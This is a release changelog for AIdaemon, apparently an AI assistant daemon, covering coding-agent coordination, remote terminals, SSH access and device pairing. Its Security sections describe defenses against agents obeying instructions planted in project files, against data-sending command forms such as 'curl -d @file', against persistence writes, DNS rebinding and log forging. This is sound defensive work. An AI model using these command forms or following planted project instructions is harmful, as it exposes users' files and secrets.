- **Antigravity CLI takes handed work on its own sign-in, anywhere.** Google's Antigravity terms (section 6) now allow running `agy` behind another app's interface over the Agent Client Protocol and calling it as a tool or subagent from another harness. AIdaemon and other coding agents may hand it work on your own Antigravity sign-in in the background too, not only in a Code session you watch, and the warning about Google's terms is gone. A Gemini API key remains an option.

## [0.27.1] - 2026-11-30

### Added

- **SSH over remote access.** From another computer whose app is paired with your daemon, plain `ssh` reaches the daemon's computer by its key, with no open port, account or VPN. `aidaemon ssh-config home >> ~/.ssh/config` (or `aidaemon-app ssh-config`) writes two hosts, each with `ssh-proxy` as its `ProxyCommand`. `ssh home` goes through to that computer's own `sshd`, which signs you in as usual, so `scp`, `rsync`, `git` and editors' remote modes work (`[client_gateway.remote.ssh] system = true`; `sshd` must be a loopback address). `ssh home-terminals` goes to the daemon's own SSH server, which serves only your terminals: pick a running one or open a new one (`new`, `list`, `attach <n>`). It is the same session the app shows, it keeps running when you disconnect (`~.`) and across daemon restarts, and `exit` ends it (`terminals = true`; no `sshd` needed, and the paired device's key is the sign-in). Both are off by default; turn them on from the app's Settings (which asks you to approve) or `config.toml`. The change applies immediately with no restart, and turning one off ends its open sessions. Only paired devices that may use a terminal get in. Revoking a device ends its SSH sessions. The terminals' host key is `~/.aidaemon/ssh-host-key`.
- **App: new project from the sidebar.** A plus on the Projects heading opens the new project form, as the Terminals heading's plus opens a terminal; it replaces Home's New project row.
- **App: native folder picker** for a project folder on a desktop connected to its own computer.

### Changed

- **Your message reaches a running coding-agent lead at once.** A message to a coding-agent conversation whose lead is still running goes to the lead's inbox and is shown with its next coordination result, instead of starting a new run only after the lead ends (one waited 49 minutes).
- **Peer reports carry the whole answer.** A coding agent's report summary holds its findings in full (it was cut to three sentences, so a reviewer's findings never reached its lead), and a long report spills whole to a file the result names. `list_peers` shows how long each peer has been idle and when its session would resume without a warm cache.
- **Coding-agent conversations are the owner's to remember,** and messages that go to a coding agent as written skip memory recall (each spent about a second and a filter call on a block nothing read).
- **Setup guidance** is no longer shown once its steps are done; browser setup is offered only when the web app is installed; on Windows the terminal setup command is shown ready for PowerShell.
- **README and package description** call the part you ask things an assistant.
- **CI:** the iOS simulator and TestFlight jobs are off until the app ships on iOS; pushes to a release branch skip the app jobs when nothing the app is built from changed since that branch's last passing run.

### Fixed

- **A resumed Claude Code run records its own cost,** not its session's running total. A failed run keeps its last message and output tail instead of the raw stream.

## [0.27.0] - 2026-11-29

### Upgrading

- **SDK:** `aidaemon_core::ProviderError` has a new variant, `NotConfigured` (no model connected), and `aidaemon_events::ProviderErrorKind` likewise; an exhaustive `match` needs an arm for it. `aidaemon-client-protocol` 1.68 adds optional fields to `Welcome` and `Glance`, so struct literals need them (see crates/CHANGELOG.md).
- **A model is optional:** an existing config keeps its `[provider]`; a config without one now starts the daemon instead of setup mode.

### Added

- **A model is optional.** A first run starts the daemon with no model (the starter config has no `[provider]` table; coding agents are on) instead of waiting in setup mode for one. Terminals and coding-agent conversations work with none. A conversation that needs AIdaemon's own model shows **Connect a model** above its composer, which runs the familiar model step against the running daemon and applies the model at once, with no restart; Settings → Models has the same panel, and the first screen offers a terminal, a coding agent or a chat. A model that fails its test leaves the daemon with none and the config unchanged A device that may not connect one (only one that may answer every approval does) is told so from the start instead of on its first press (protocol 1.68: `no_model`, `model_connected`, `may_connect_model`, `model_setup`).
- **With no model nothing calls a provider:** background memory work, skill promotion, model upgrades and the key check skip quietly; scheduled tasks, mandates and triggers skip each firing and tell you once ("… needs a model to run"); a chat bot answers "No model is connected. Connect one in the AIdaemon app."; a command a model would judge needs your approval, and a call after untrusted content goes to you where you can be asked (else it is refused); a turn cut off before a restart with no model ends once instead of retrying.
- **Terminals from any device.** Open your own terminals from the app on a computer, phone or the web (Chat · Code · Terminal on a new screen, or New terminal in the drawer): a login shell, or an installed coding agent typed into it, in a folder you choose. Several run at once, tied to no conversation, and two screens can share one (the screen you type on sets its size). On a phone the terminal takes typing directly, with a key bar (Esc, Tab, Shift+Tab, Ctrl, Ctrl+C, arrows, Backspace, Enter) (protocol 1.64).
- **Shells outlive the daemon** on macOS and Linux: a terminal host process (`aidaemon term-host`) holds them, and a restarted daemon (an update, a crash) picks each one up where it was, with what runs in it. `AIDAEMON_SHELL_HOST=off` keeps shells in the daemon, as on Windows.
- **E-ink readers can use terminals:** a reader at Full access that the owner allows (Settings, Paired devices) gets a Terminal tab in project folders: list, open, read and type into terminals.
- **E-ink mark up:** circle, underline and write on an agent's answer with the pen, with an eraser; a status line shows what the open conversation's work is doing.
- **Telegram terminals are terminals of the shared registry,** so they show in the apps' Terminals too.

### Changed

- **`aidaemon setup` works with an existing config,** writing the provider into it.
- **First-run setup starts at the optional chat step;** the first conversation's greeting waits for a model.
- **Terminal latency:** keystrokes and their echo go at once (Nagle off on the gateway and the app's local bridge).
- **Attaching to a terminal redraws its screen and scrollback** as the daemon holds them, instead of replaying recent output.
- **Terminals use JetBrains Mono NL** with box drawing and symbols, on Android too.
- **The app builds on upstream nsh at a pinned commit** (0.7.2 plus merged fixes incl. #3631, #3633, #3635, #3637, #3640, #3643) until nsh 0.7.3; its Android Java runtime (classes.dex) is built from the same commit (`scripts/ci-nsh-runtime.sh`), as the 0.7.2 CLI's prebuilt one crashed the pinned app at launch.

### Security

- **A pairing code shown on the owner's own screen no longer pairs at once:** the owner confirms the device that redeemed it on that screen, and the prompt says when approving lets the device open a shell. Before, a code seen over a shoulder, on a shared screen or in a screenshot paired a stranger.
- **The loopback listener refuses requests for hosts it is not published at** (DNS rebinding: a web page pointing its own domain at this computer could read what answers without a token), and logs a warning naming `public_url`.
- **The Node Gateway believes `CF-Connecting-IP` only with the Cloudflare adapter;** through any other tunnel the client writes it, so made-up addresses no longer get a fresh budget each.
- **Redeeming an offer admits only the redeemer's key;** legacy devices get a 14-day grace.
- **A dropped bridge closes its shells, and a pairing request cannot ask for the terminal grant.**
- **An e-ink reader runs 4 terminals at most and loses them with its access:** the terminals a reader opened close when it is unpaired, lowered, has its scopes changed or its terminal grant withdrawn. The owner's terminals stay. Before, a reader could fill the daemon's shared limit of 16 and leave them running after it was unpaired.
- **Only a device that may use a shell itself can let a reader use terminals.** Before, a device that could answer every approval but not control the daemon could grant it.
- **`client_log` is limited to 600 lines a minute per device and writes each line quoted and escaped,** so a device cannot roll the daemon's log over to push out what it did, or forge a `device=` field or hide text with bidi characters.
- **Two terminals opened at once no longer pass the shell limit together.**

### Fixed

- **The Telegram and relay terminal bridge works with `[shells] enabled = false` again.** Turning app shells off had also stopped the bridge's own terminals ("Failed to spawn shell").

## [0.26.1] - 2026-11-28

### Security

- **The e-ink bridge's rate limits also count each IPv6 /48 (8× one address's limit) and /32 (32×),** so a network holding a large block can no longer fill the bridge's caps one /64 at a time.
- **A ChatGPT sign-in left open ends after 15 minutes,** the loopback wait's own limit: a sign-in finished by pasting the address no longer stays open, joined by every later Sign in, until someone presses Cancel.

## [0.26.0] - 2026-11-28

### Upgrading

- **SDK:** `aidaemon_channels::context::ChannelContext` has a new public field, `sender_ceiling` (the device ceiling a message carries). A struct literal needs `sender_ceiling: None`, or start from `ChannelContext::internal()` / `ChannelContext::private(..)`.

### Added

- **E-ink access: use AIdaemon from a Kindle's browser.** Turn it on under Settings → Connections → E-ink access (or `[client_gateway.eink] bridge_url`), open `eink.aidaemon.ai` on the reader and pair it from Settings with the code it shows, or scan its QR code and type its 4-character check code. The reader reaches the daemon through a bridge that only relays end-to-end encrypted frames (`bridge.aidaemon.ai`, or your own `aidaemon-bridge`). It can chat, follow and steer coding sessions (typed or handwritten), and answer agent approvals. Each reader has a level, set under Paired devices: **View only**, **Limited** (its runs are held to Medium: anything that sends data out, deletes or changes configuration waits for your phone or computer) or **Full**. A reader never reaches a shell, settings, pairing or lasting grants (protocol 1.62–1.63).
- **Memory can be edited, archived and restored** from the Memory page, which shows the true total, a Needs review view and an Archived view (protocol 1.61).
- **Paired devices can be removed** from Settings; each row says when it was paired and last used, and warns when unused for 14 days.
- **OpenCode** (`opencode acp`) is a coding agent, found on `PATH` like the others, with every action checked.
- **Changes shows what an agent committed:** each repository's commits since the conversation began working there, with their files and diffs (protocol 1.60).
- **An agent's thread is no dead end:** copy or edit what it was asked into a follow-up, and Try again after a failed or stopped exchange.
- **Watching automations adapt better:** outcomes are attributed to the actions that caused them, and the owner can steer a running one.

### Changed

- **Each coding agent says whether another agent may hand it work on its sign-in** (its maker's terms), checked at every delegated launch: Antigravity on its own Google sign-in takes handed work only in a Code session you drive and watch; OpenCode's plan sign-ins are left out of handed work.
- **ChatGPT sign-in:** pressing Sign in while one is under way joins it instead of cancelling it; only the device that started it sees its start; a paired device's sign-in can finish in a browser on the daemon's computer, or with Paste and finish elsewhere.
- **An agent's steps fold by one rule,** and each hand-off reads as one row; only an agent's first hand-off stands out.
- **A coding agent is stopped only for changing or opening the daemon's database,** not for listing its files.
- **The Memory list's duplicate check is fast** on thousands of memories (it took ~17 s).

### Fixed

- **A new conversation's first message shows as sending at once** instead of "Loading…".
- **The owner's follow-up to a run may work in that run's folder** (a peer's worktree outside the project).
- **A peer resumed later gets its kept branch in the folder it worked in,** and a peer worktree still in use is released only once its run ends.
- **A coding agent whose turn ended finished is judged by its work** when its program then exits with an error.
- **The app reads the coding agents again when one's run fails,** so the picker stops offering an agent taken out of use.
- **OpenRouter usage reads expand a `${ENV_VAR}` key** written in `config.toml`.
- **A device's sign-in challenge is logged at debug,** not every 2 s.

### Security

- **SQLite updated for CVE-2026-119375** (RUSTSEC-2026-0459): `libsqlite3-sys` 0.40 through `sqlx` 0.9.1.
- **A run started or steered from a Limited e-ink reader stays capped** in the turn that answers once its background runs or coding agents end, after a restart, and in a task lead's executors.
- **A follow-up's write access to a run's folder** applies only to a run of the same conversation, and never from a capped device.
- **OpenCode asks before every edit, command and web fetch** (its own default allows them), so its checked mode really checks.
- **E-ink project folders are judged where their links lead,** and system folders (`Library`, `AppData`, `bin`) are refused.
- **The bridge limits pairing joins** per address and per session (guessing codes could take other readers' waiting pairings), and bounds its per-route records; the daemon's connector caps the connections a bridge can open.
- **The e-ink page keeps no approval's exact request at rest,** clears its saved screens when sign-in is refused or a new pairing starts, and its content policy no longer allows `data:` images.
- **Git output read for the Changes view is capped** at 32 MB, and the database guard catches SQLCipher key pragmas in here-documents.

## [0.25.1] - 2026-11-26

### Upgrading

- **ChatGPT sign-in must be done again.** Logins made with the borrowed Codex CLI client are no longer used; run `aidaemon auth login openai` (or sign in from Settings) to connect your ChatGPT account through Sign in with ChatGPT.
- **`generate_image` now needs an OpenAI API key.** It uses OpenAI's metered Images API instead of the ChatGPT backend, and says how to configure the key when none is set.

### Added

- **Conversations can be deleted from the app** (Delete…, with a confirmation; protocol 1.59). An erased conversation, deleted here, elsewhere or by `/wipe`, leaves nothing behind: no client-log events, no run records, no coding-agent result posted after the erase, and an app that was away drops it on its return.
- **A message you send shows at once,** as sending and then sent, until the daemon shows it back with its turn.
- **A coding-agent conversation keeps one team of peers across exchanges,** and across a daemon restart: the next run of its lead continues the board and finished peers, and a worktree peer resumes in its kept branch.

### Changed

- **ChatGPT uses OpenAI's official Sign in with ChatGPT flow** and `api.openai.com/v1`; truncated streams no longer run incomplete tool calls.
- **The model picker offers what each provider lists now** (refreshed every 15 minutes) and leaves out a provider whose account cannot answer (no credit, rejected key, used-up quota) until a later trial call passes.
- **A safety judgment whose primary model cannot answer falls back to each failover provider's strongest model,** not its fast tier.
- **Gemini CLI can sign in with a Gemini API key;** every coding agent keeps its own sign-in by default.

### Fixed

- **The app's history pages back through the whole stored conversation,** not only the model's newest few dozen messages, and the first message after a restart joins the stored history.
- **Messages waiting for their turn survive a daemon restart** and run in order once the cut-off turn has continued.
- **Queued coding-agent follow-ups keep their peers endpoint** and their conversation's peer tree, and no longer repeat history the agent's own session already holds.
- **A coding agent whose first readiness check timed out is asked again a minute later** instead of staying out of the Code picker until a restart.
- **The composer's Send button stays inside the frame on narrow phones,** and the details pane's tabs sit on its header line.
- **The Delete dialog no longer doubles a title's punctuation** ("Delete … ready.?").
- **A stale app's refused remote sign-in is logged once an hour per device,** naming the device, not every two seconds.

## [0.25.0] - 2026-11-26

### Added

- **Coding agents give each other files, not just paths.** `cli_agent` runs and the peer tools `delegate_cli`, `message_peer` and `post_board` take `files`: the daemon checks the sender may read each one (never a secret; at most 8, 20 MB each) and names it in the recipient's prompt or message, copying it into the recipient's working folder (under a self-ignoring `.aidaemon-shared/`) only when the recipient's sandbox can't reach the original.
- **A coding agent whose plan runs out of usage pauses instead of failing.** When a run fails, the daemon asks the agent's own account (Codex: `account/rateLimits/read`, typed) whether it is out of usage; the run then reads "Codex ran out of usage on its plan; it resets at 11:07 PM", the agent is not started again until then (a coordinator is told to hand the work elsewhere, and `check_peer` reports it), and the app's Agents tab shows "out of usage until …" with a clock, then "usage reset · can continue" and a **Continue** button (protocol 1.58).
- **Address a specific coding-agent session from the composer,** including a note to one that is still working (mid-run notes).
- **The agent run view reads at a glance:** finished work between milestones folds into one line ("Changed 3 files · read 6 files · ran 2 commands"), each changed file opening its diff; hand-offs name their agents ("Handed work to Claude Code and Codex") and open their runs; calls to the coordination tools read in plain words; the Permissions section lists only what was refused, declined or unanswered (protocol 1.56, 1.57).
- **Coding agents are shown by their makers' marks** (protocol 1.53).
- **Antigravity CLI (`agy`) can sign in with a Gemini API key.** Settings → Models → Coding agents offers "Its own sign-in" (the default, unchanged) or "Gemini API key": the key is kept in the keychain and handed to `agy acp` at launch, in its own data folder (`~/.gemini/aidaemon-agy`), so your own agy sign-in and sessions are untouched. While agy runs on its own sign-in, a short note links Google's FAQ, which prefers a Gemini API key for agy driven by other apps.
- **The phone drawer closes with a swipe** to the left; Settings, Automations, Memory and System share one navigation bar, and Settings is a gear in the drawer's header.

### Security

- **In a group chat, the requester's earlier messages vouch for an address too;** other participants' never do.
- **A file written by a run that read untrusted text stays untrusted for whoever reads it next,** while its content is unchanged.
- **Revoking a device ends every file link it holds at once** (the link key rotates); the app fetches fresh links for its other devices.
- **Linux confined runs create a repository's missing `.git/hooks` first,** so it is mounted read-only too.
- **`render_pdf` renders a private copy of the approved bytes,** so nothing can swap the file between the check and the render.
- **Approval buttons wait again whenever the card moves under the pointer,** and the settings dialog and command palette are armed the same way.
- **A coding agent's result is untrusted output wherever it ran,** since it may follow instructions it found in a project.
- **One approval gate for configuration, OAuth, HTTP auth, skills and scheduling** (`manage_config` took any approval before).
- **Auth probes (`manage_oauth`, `manage_http_auth`) connect through the public-only client:** no redirects, no private addresses.
- **Provider base URLs must be https,** or plain http only to a loopback or private address.
- **Owner-only files are written atomically** (a private sibling renamed over the file).

### Changed

- **The README leads with what AIdaemon does for anyone,** with screenshots and two short clips of the app (a conversation, automations, the phone, and coding agents working as a team); the crate's description and keywords say the same.
- **The app's conversation list names the coding agent a conversation is set to** (`project · Claude Code`; just the agent inside a project), so a conversation whose messages go straight to a CLI stands apart. A conversation's agents line under its row opens its Agents tab.
- **The app is on Native Shell 0.7.1 from crates.io,** no longer a fork of 0.6.1: dictation comes from the `nsh-extra` speech module, the desktop app draws in an explicit main window that quits the app when closed, and CI and releases use the 0.7.1 `nsh` CLI.
- **Background coding-agent runs have no total-time cap by default** (`cli_agents.background_timeout_secs` defaults to 0): an agent still producing output runs as long as it needs, and `idle_timeout_secs` stops a stalled one.
- **The connection dot by the app's name shows only when something is wrong;** the drawer has no close button.
- **Conversation rows are two lines on desktop too** (title, then project · agent).
- **The runtime is split into `aidaemon-runtime-base`, `aidaemon-runtime-core` and `aidaemon-runtime`,** so an edit recompiles less; modules moved between them.
- **Breaking for SDK users:** 0.25.0 drops public items nothing used (`plans::tracking`, `plans::detection`, the old skills prompt builders, unused items in `aidaemon-channels` and `aidaemon-memory`).

### Fixed

- **The Changes tab's file tree no longer freezes the page** when a folder is closed.
- **xAI and ChatGPT tool results:** xAI no longer gets orphan function-call outputs it refuses, and ChatGPT keeps tool-result images.
- **A browser paired from a link keeps its daemon's iroh address,** and a remote link that drops reconnects at once instead of waiting out a dead dial.
- **One long run no longer fills the client event log** (only a run's newest update is kept; 12 GB seen).
- **Stored memory times** written by SQLite read back correctly, and Telegram's plain-text fallback keeps `my_var_name` intact.
- **A claimed bot's access ids go to its own config entry,** not always the first.

## [0.24.0] - 2026-11-25

### Security

- **Project instructions from outside your trusted folders taint the run.** An `AGENTS.md` or `CLAUDE.md` loaded from a folder the owner did not configure (a repository cloned into a temp folder, a download) marks the run as having read untrusted text, so its sends are checked; the owner's own `~/.aidaemon/AGENTS.md` and configured project roots stay trusted.
- **A quiet automation's run that is handed its previous report starts tainted.**
- **In a group chat only the requester's own messages vouch for an address.** A URL another participant typed no longer passes the exact-outbound check on the owner's turn.
- **Git run by the daemon executes nothing a repository's own config names.** Hooks, fsmonitor and signing are off, and filter, diff and merge drivers from the repository's local config are replaced, for peer worktrees, coding-agent diffs, the app's code view and the project file list.
- **Linux confined runs keep `.git/hooks`, `.git/config` and `.husky` read-only** inside their write folders, as macOS already did.
- **`render_pdf` approval covers the file's content,** not only its path: a file changed after approval is refused.
- **File links expire after 24 hours;** the app fetches fresh ones when a picture's link has expired.
- **The node gateway's sign-in rate limit is kept per source address,** so one machine inventing ids cannot lock out others.
- **The app's Allow buttons arm one second after a card appears or the agent moves the view,** so a click aimed elsewhere cannot approve a card that just slid under it.

## [0.23.1] - 2026-11-25

### Fixed

- **The Apple Silicon Mac download builds again.** `hdiutil` sized the disk image too small for the app and failed, so 0.23.0 never shipped: the image is now sized from the app's folder. 0.23.1 carries everything listed under 0.23.0.

## [0.23.0] - 2026-11-25

### Added

- **Coding agents show their work as it happens.** Claude Code, Codex and ACP agents report typed events (each step, its plan, usage, its end), and the app shows every background run over the composer and in the transcript under the reply that started it: what it is doing, elapsed time and Stop while it runs, how it ended and which files it changed afterwards (client protocol 1.46–1.49). Runs one request started read as one piece of work ("2 agents working together · 1 done") with Stop all.
- **Talk to a coding agent directly.** Each agent session in a conversation is a participant with its own thread: a finished agent takes a follow-up in its own session (Claude Code, Codex, ACP agents that can load a session), with attachments, dictation and multiline input. A code conversation can be set to a coding agent instead of a model from the composer's picker, and Settings → Models lists each agent's models and lets you choose one.
- **Coding agents coordinate as peers.** A lead agent can hand work to another configured agent over a scoped local MCP server, in a worktree of its own when it writes; a peer never runs with more access than its lead.
- **Coding agents queue instead of failing.** Up to six run at once; a launch past the cap, or a message whose folder another run holds, waits in line and starts by itself. Agents given the same task side by side all start when what they may change does not overlap, and a restart reports agents it cut off and restarts ones that never ran.
- **Agents answer with typed reports.** Claude Code and Codex end their runs with a report in fields (summary, changed files, checks), shown as text, and a turn its agents fully answered ships no restatement.

### Changed

- **An unowned bot is claimed with a one-time code.** A Telegram, Slack or Discord bot with no owner yet answers only a direct message carrying its claim code (`/claim XXXX-XXXX-XXXX`), shown where the bot was connected (the `/connect` reply, the setup screen, or the daemon log for bots from config). The first person to message it no longer becomes its owner.
- **Self-update installs only signed releases.** Release archives are signed with the project's ed25519 key (`scripts/release-signing-key.pub.pem`); the updater refuses an unsigned or mis-signed release and never runs as root, and `install.sh` checks the signature. The legacy Linux `install-service` unit runs as the sudo user.
- **The daemon reads its config from `AIDAEMON_HOME`, then `~/.aidaemon` when it holds a `config.toml`, then the current directory.** `memory-export` no longer walks parent directories for a `.env`.
- **The database key moves to the keychain** after the encrypted database opens, where a keychain is available; plaintext copies left by the encryption migration are deleted once the encrypted database verifies.
- **Challenge sign-in names the daemon it is meant for** (client protocol 1.51). Apps older than 0.23.0 need an update before signing in from another device by challenge; socket sign-in over iroh is unchanged.
- Large modules are split by concern (the terminal tool, the terminal bridge, the mandate store, the cli_agent tool), and tests moved beside the code they test.

### Security

This release closes the findings of a full audit:

- **Approvals cover more:** `manage_config enable_stt` (which ran a shell with a model-chosen path), `restore` and unsetting a guarded table; `manage_mcp` starting a project server (only the exact entry its card showed; blank names refused), `set_env` and `remove`; saving skills and learned API guides; enabling or removing CLI agents; changing an automation's instructions, workspace or schedule; writes that plant persistence (shell start-up files, LaunchAgents, systemd units, cron, git hooks, `~/.aidaemon/AGENTS.md`); `render_pdf` of a page that reaches beyond its folder.
- **Terminal:** builds and tests on the host count as egress after untrusted content; the command classifier reads scripts where the call runs; "allow for session" covers only its own chat and the program's subcommand, never a call that runs more through its flags (`git -c`, `curl -d @file`, interpreters with `-c`); the confined tier refuses home, hidden, system and secret folders and cannot write git hooks or configuration.
- **Browser:** approval cards name the live page and show the script; a session approval covers one site.
- **Untrusted content:** goal, scheduled and executor results keep their untrusted mark; a quiet automation's previous report and email trigger content arrive wrapped as data; every daemon marker shape in external content is defused.
- **Memory:** owner facts reach only the owner's turns; `remember_fact` scopes by channel; `manage_memories` list and search filter by audience.
- **Paired devices and the app:** a paired device cannot pair or unpair devices through a slash command; a link never moves a paired browser to another daemon without confirmation; pairing links are always confirmed and name the daemon; the client refuses unencrypted http to another computer; content links open only as web or mail links and remote images load on request; approval keys in the terminal app arm after a second; the daemon fingerprint is random per install; signed file links read only the file they were made for.
- **Secrets and network:** the ChatGPT token goes only to chatgpt.com; provider clients follow no redirects; outbound fetches block embedded-IPv4 and reserved ranges; CLI token stores, shell histories and browser profiles count as secrets; config files and bot attachments are owner-only from the first byte; key-bearing statements stay out of the log; coding-agent run files live under `~/.aidaemon/run`.
- **Supply chain:** CI actions are pinned to commits with a read-only default token; Homebrew hashes and the relay servers' downloads are verified; `url` 2.5.9 (RUSTSEC-2026-0592) and `cookie` 0.18.3 (RUSTSEC-2026-0594).

## [0.22.1] - 2026-11-23

### Fixed

- **The Apple Silicon Mac download builds again.** Packaging its disk image failed on CI with no message, so 0.22.0 never shipped: `hdiutil` now shows what it reports and tries again a few times, and the packaging script says when the app is signed and verified. 0.22.1 carries everything listed under 0.22.0.

## [0.22.0] - 2026-11-22

### Added

- **Nodes on your network reach the daemon directly.** The Node Gateway is also served on this computer's local address over HTTPS (on by default; `[nodes.gateway.lan] enabled = false` turns it off), with a certificate from the daemon's own CA, reissued when the address changes. Nodes that report the `gateway.trust` capability get the local address first in their heartbeat's `gateway_endpoints`, with its CA in the new `gateway_trust`, over the channel they already use, and verify the listener against it from then on; other Nodes see no change. The Rust Node SDK and the simulator follow it (`switch_gateway`).
- **Your phone reaches your daemon from anywhere, with no tunnel.** Remote access over iroh is on whenever the Client Gateway is: the daemon keeps a key of its own (`~/.aidaemon/remote-key`), pairing links and QR codes carry its address, and the app pairs and connects over it, directly between the devices when the network allows and through a relay otherwise (the project's relay, `relay.aidaemon.ai`, or your own `iroh-relay` in `[client_gateway.remote] relays`; `deploy/` holds how the project's servers are set up). Traffic is end-to-end encrypted; a relay sees only the two addresses. Over this path a device may only pair and sign in until it has a session, a session works only from the device that signed in for it, and the owner's local token is refused. Pictures and files, live views, conversation shells and `aidaemon share-screen` work over it too, through a local bridge in the app (on `127.0.0.1` behind a random secret path) that carries each request over the same connection. `[client_gateway.remote] enabled = false` turns it off.
- **Use AIDaemon from your phone with no install.** The web app also runs on a site of its own (`https://app.aidaemon.ai`): a pairing link or QR code opens it on the phone, already paired, and it reaches your daemon by key through the relay, end-to-end encrypted, with nothing on your computer open to the internet. The phone app opens instead where it is installed. First-run setup asks one question for it, "Use AIDaemon from your phone?", with a QR code to scan or Skip for now, and `/pair_device`, `aidaemon pair` and Settings → Pair a phone give the same link. Host your own copy of the web build with `[client_gateway.remote] web_app`, or set it to `""` for links that open the app only.
- **The app runs on iOS and Android.** The phone app pairs with your daemon from a `/pair_device` link (or an opened `aidaemon-pair:` link), keeps its key in the iOS keychain or Android's private app storage, and offers "Pair again" when the daemon refuses its key. CI builds an Android APK and an iOS simulator build on every pull request; releases attach a signed APK and send an iOS build to TestFlight once their signing secrets are set. See "The phone app" in the README.
- **Pair a phone from the desktop app.** Settings → Paired devices → Pair a phone shows a QR code the phone's camera opens, a **Send to my phone** button (the system's share menu: Messages, mail, AirDrop) and **Copy link**; you approve the phone right there. The phone app also picks up a pairing link you copied.
- **The app shows its own version.** The System page lists "This app" (for example `0.22.0 (57)`) beside the daemon's version.
- **Pairing links open the phone app.** `/pair_device` replies with a link to your own daemon's pairing page (`/client/v1/pair#…` at its public address) to tap on the phone, and the QR codes (the desktop app's and `aidaemon pair`'s) carry it too: chat apps and phone cameras open it, and the page opens the AIDaemon app (or its store page when it is missing) or pairs the browser instead. The pairing details stay in the link's fragment, which the browser never sends to the server.
- **A terminal in every conversation.** The app's conversation details have a Terminal tab: the conversation's own shell, started in its project's folder with a clean environment and kept running on the daemon, with End and Restart (client protocol 1.42; `[shells]` turns them off). Only a device that may approve with no risk ceiling can open one. The agent can read it (`shared_terminal`) and type a line into it only once you allow that exact text on a card.
- **The live browser docks in the conversation.** The Browser tab shows the agent's live browser view in the details pane instead of over the window.
- **Send a waiting message now.** A message queued for its own turn has **Send now**, which hands it to the running work at its next step without interrupting anything (client protocol 1.41).
- **The System page lists your devices and the connection.** Each Node shows its name, kind, whether it is online, its firmware and how its last heartbeat arrived (client protocol 1.44), and the page says how the app reaches the daemon: this computer, peer to peer (direct or via relay) or a tunnel.
- **Pair again without a cable.** An app the daemon refused, or that has not reached it for two minutes, offers Pair again, and a pairing link opened at any time is used (asking first when the app is already paired).
- **Background jobs resume after a restart.** A job a restart cut off is started once more in its chat, told to check what the stopped run did and continue; a job that was mid an outside call, or was cut off again, is only reported.
- **Apps find a daemon that moved relays.** A daemon on the project's relays publishes which relay it is on to `dns.aidaemon.ai` (the relay URL only, signed with its key, never an IP address), and an app whose saved relay no longer answers looks the daemon up by its key. Self-hosted relays use neither. A daemon built without the `remote` feature (on by default) serves loopback and tunnels only.

### Changed

- The app and its CI and release builds use nsh 0.6.1 (fixes to reactive memos, keyed rows and animations).
- The web app raises the iPhone keyboard when you start a new conversation (nsh 0.6.1 from a fork with an autoFocus fix, longbridge/nsh#2889, until it is released); a narrow window's drawer slides out smoothly and keeps its list between openings.
- **Android builds publish themselves.** Releases, and the new "Android beta" workflow (run by hand from any branch), build the signed app and upload it to Google Play's internal testing track once a service account key is set (`PLAY_SERVICE_ACCOUNT_JSON`); `scripts/ci-android-package.sh` holds the steps for both.
- **The name is AIDaemon.** The app, messages, help text, README and crate descriptions say AIDaemon. Commands, crate names and the domain stay lowercase `aidaemon`; release file names (`AIdaemon-macos-*.dmg`, `AIdaemon.app`) and the Windows scheduled task keep their current names so downloads and existing installs keep working.
- **`--help` and the installer point to the current commands.** `aidaemon --help` lists `setup`, `service install` and `service uninstall`, and marks `install-service` as the legacy system-wide service. `install.sh` suggests `aidaemon-app`, `aidaemon setup` and `aidaemon service install` instead of the old setup wizard and `install-service` (#21).
- **README:** the SDK installs from crates.io (`aidaemon-sdk = "0.22"`) and the daemon with `cargo install --locked aidaemon`.
- **One permission level.** AIDaemon has one permission level, Read only, Standard or Full access (`[authority] owner_default`, client protocol 1.43), that its own turns, sub-agents and specialists follow; Full access is the terminal's trust-all and `/trustall` switches the same setting. Each coding agent follows it ("Same as AIdaemon") or is stricter (`[cli_agents.permissions]`), and Settings shows the level and any capped pick. Older settings move into the config once at start without widening anything (trust-all rows, `permission_mode = "yolo"` and `owner_default = "unrestricted"` become Full access or Standard). Raising the level from an app or a chat takes one approval from a paired device (or a chat's own `/trustall on confirm` when none is paired); lowering it is immediate.
- **Longer terminal output.** Terminal output keeps 16k inline (was 4k); a longer output is saved whole in the session's spill folder, and the cut keeps head and tail and names the file holding the rest.
- **Claude reuses the conversation's prompt cache.** Earlier turns end in a cache breakpoint of their own, so the next turn reads the conversation from cache, not only the system prompt and tools. Claude's summarized thinking is kept on each call's event, secrets redacted.
- **`web_fetch` keeps a page's structure.** Headings and block breaks come through as markdown, led by the page's title.
- **Terminal logs never carry command text.** Logs at INFO and WARN show a command's program and a fingerprint; the full command stays in the call's record.

### Fixed

- **A phone connects right after pairing.** The link started by the pairing screen stopped when that screen gave way, so a newly paired phone stayed on "Connecting…" until the app was opened again; the link now outlives the screen that starts it.
- **The app reconnects at once when you come back to it.** Back in the foreground (or a computer back from sleep), the app checks its connection right away and tries again now instead of after the retry wait it built up in the background, and a drop that happened while you were away does not show as an outage while it reconnects.
- **The app no longer hangs on "Connecting…".** Signing in and opening the connection time out (30 s and 20 s) and the app shows why, instead of waiting forever on a network that drops packets; error messages name the underlying cause. The daemon logs each device sign-in, accepted or refused.
- **`aidaemon app` and `aidaemon tui` work on a fresh install.** With no config yet they open `aidaemon-app`, whose first run sets AIDaemon up, instead of failing with "The Client Gateway is off". `app`, `tui`, `pair`, `web` and `client-token` also find `~/.aidaemon/config.toml` when run from another folder (#20).
- **Settings nothing reads now say so.** `[provider] streaming` and `[people] auto_extract`, `auto_extract_categories` and `restricted_categories` log a warning at startup; `restricted_categories` never kept any category out of memory (#22).
- **An API key sent over plain HTTP is flagged.** An OpenAI-compatible provider whose `base_url` is plain `http://` to another machine logs a warning at startup, since the key crosses the network unencrypted. Local servers (`localhost`, `127.0.0.1`, `::1`) and keyless servers are unaffected (#23).
- **An Anthropic spend limit fails over.** Anthropic's spend-limit error is treated as a used-up quota, so every model call, the safety check included, goes to the failover provider instead of failing.
- **ChatGPT tools with optional arguments.** Under strict schemas, unset optional arguments are sent as null and dropped, instead of placeholder values that made tools refuse the call.
- **A long write cut off at the output limit recovers.** The model gets more output room and is asked to work in smaller parts instead of the turn ending.
- **Memory keeps rules to their scope and your corrections.** A rule you limit to this chat, task or request is never stored as a lasting preference, and background extraction no longer brings back a value you corrected later.
- **Stopping work.** A stopped run's terminal command ends with it (a stopped sub-agent kept writing); a stop that asks for more ("stop it and delete what it made") stops the work and then runs the rest as a turn; the untrusted-call check counts messages you sent while the run worked.
- **Removed approvals stay removed.** A terminal approval you removed, or `/trustall off`, came back at the next restart.
